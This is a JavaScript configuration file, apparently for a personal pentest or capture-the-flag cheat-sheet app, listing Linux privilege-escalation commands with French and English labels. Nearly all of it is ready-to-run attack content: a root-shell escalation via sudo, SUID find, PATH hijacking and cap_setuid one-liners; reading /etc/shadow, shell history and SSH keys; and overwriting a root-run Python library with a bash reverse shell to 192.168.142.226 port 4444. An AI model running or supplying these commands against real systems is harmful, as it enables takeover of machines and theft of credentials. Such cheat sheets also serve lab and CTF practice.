const toolsLinuxConfig = {
  "background": "../assets/images/atlantis.png",
  "tools":
  [
    {
      "id": "linpeas",
      "name": "linPEAS",
      "desc": "Automated Linux privesc checks",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Télécharger & lancer] — wget linpeas.sh; chmod +x linpeas.sh; ./linpeas.sh",
        "[Pipe direct] — curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh",
        {
          "c": "---- Output -----"
        },
        "[Sauvegarder en fichier] — ./linpeas.sh -a | tee linpeas.txt",
        "[Sans couleurs (parsing)] — ./linpeas.sh -a -q > linpeas.txt",
        {
          "c": "---- Scope -----"
        },
        "[Scan rapide] — ./linpeas.sh -a",
        "[Superfast (skip slow)] — ./linpeas.sh -s"
      ]
    },
    {
      "id": "pspy",
      "name": "pspy",
      "desc": "Monitor processes and cron jobs without root",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Run (64-bit)] — ./pspy64",
        "[Run (32-bit)] — ./pspy32",
        {
          "c": "---- Options -----"
        },
        "[Commandes seulement] — ./pspy64 -pf -ci",
        "[Sans couleurs] — ./pspy64 -nc",
        "[Events fichiers] — ./pspy64 -d -i 1000"
      ]
    },
    {
      "id": "sudo",
      "name": "sudo (misconfig)",
      "desc": "Abuse sudo rules for privesc",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Lister les droits sudo] — sudo -l",
        {
          "c": "---- Abuse -----"
        },
        "[Shell root direct] — sudo /bin/bash",
        "[Binaire NOPASSWD] — sudo <binaire_autorisé>",
        "[Vérifier sur GTFOBins] — Comparer chaque binaire autorisé avec GTFOBins"
      ]
    },
    {
      "id": "suid",
      "name": "SUID exploitation",
      "desc": "Use SUID binaries to gain root",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Chercher les SUID] — find / -perm -4000 -type f 2>/dev/null",
        "[Chercher les SGID] — find / -perm -2000 -type f 2>/dev/null",
        {
          "c": "---- Analyse -----"
        },
        "[Comparer avec GTFOBins] — Vérifier chaque binaire trouvé sur GTFOBins",
        "[Exemple find abusable] — find . -exec /bin/sh -p \\; -quit"
      ]
    },
    {
      "id": "path",
      "name": "PATH hijacking",
      "desc": "Exploit insecure PATH usage",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Prépendre un dossier writable] — export PATH=/tmp:$PATH",
        "[Voir le PATH actuel] — echo $PATH",
        {
          "c": "---- Abuse -----"
        },
        "[Planter un faux binaire] — echo -e '#!/bin/bash\\nbash -p' > /tmp/ls; chmod +x /tmp/ls",
        "[Déclencher via SUID/script] — Exécuter le binaire/script vulnérable qui appelle l'outil détourné"
      ]
    },
    {
      "id": "capabilities",
      "name": "Capabilities",
      "desc": "Abuse Linux capabilities for privesc",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Lister toutes les capabilities] — getcap -r / 2>/dev/null",
        {
          "c": "---- Abuse examples -----"
        },
        "[python cap_setuid] — python3 -c 'import os; os.setuid(0); os.system(\"/bin/bash\")'",
        "[perl cap_setuid] — perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec \"/bin/bash\";'"
      ]
    },
    {
      "id": "information-for-privesc",
      "name": "What to search for",
      "desc": "privesc",
      "danger": true,
      "lines": [
        {
          "c": "ssh pour obtenir shell"
        },
        "Essayer de se SSH ? ssh [USR]@[IP]",
        {
          "c": "Environment"
        },
        "cat /etc/os-release",
        {
          "c": "---- Voir les history commands -----"
        },
        {
          "cmd": "history | tail -100",
          "color": "rgb(212, 53, 212)"
        },
        {
          "cmd": "cat .zsh_history",
          "color": "rgb(212, 53, 212)"
        },
        {
          "c": "---- Crontabs ----- (Modify for reverse shell @3am )"
        },
        "cat /etc/crontab",
        {
          "c": "---- Access key -----"
        },
        "ls -la ~/.ssh/",
        "cat /etc/hosts",
        {
          "c": "---- Docker container ? -----"
        },
        "cat /proc/1/environ | tr '\\0' '\\n'",
        {
          "c": "---- Folder/Files -----"
        },
        "/opt",
        {
          "c": "---- Username/Password : Look for /bash or /Zsh (Real user)-----"
        },
        "cat /etc/passwd",
        "cat /etc/shadow",
        "grep -v \"nologin\" /etc/passwd",
        {
          "c": "---- Règles de sudo misconfig/oublie -----"
        },
        "/etc/sudoers.d/",
        "sudo -l",
        {
          "c": "Voir qui peut modifier un fichier Ex: user death qui peut modifier pour escalader"
        },
        {
          "note": "Attendre que morpheus launch le fichier contenant la lib shutil.py",
          "color": "red"
        },
        {
          "note": "ls -l pour voir qui peut modifier",
          "color": "red"
        },
        "ls -l /usr/lib/python3.8/shutil.py",
        {
          "note": "modifier le fichier & mettre un reverse shell",
          "color": "red"
        },
        "echo \"import os;os.system(\\\"bash -c 'bash -i >& /dev/tcp/192.168.142.226/4444 0>&1'\\\")\" > /usr/lib/python3.8/shutil.py",
        {
          "note": "Attendre morpheus",
          "color": "red"
        },
        {
          "c": "---- Misconfigure right ? -----"
        },
        {
          "c": "---- Example here python is allowed root access -----"
        },
        "sudo -u death /usr/bin/python3 /home/death/getDreams.py"
      ]
    }
  ]
};
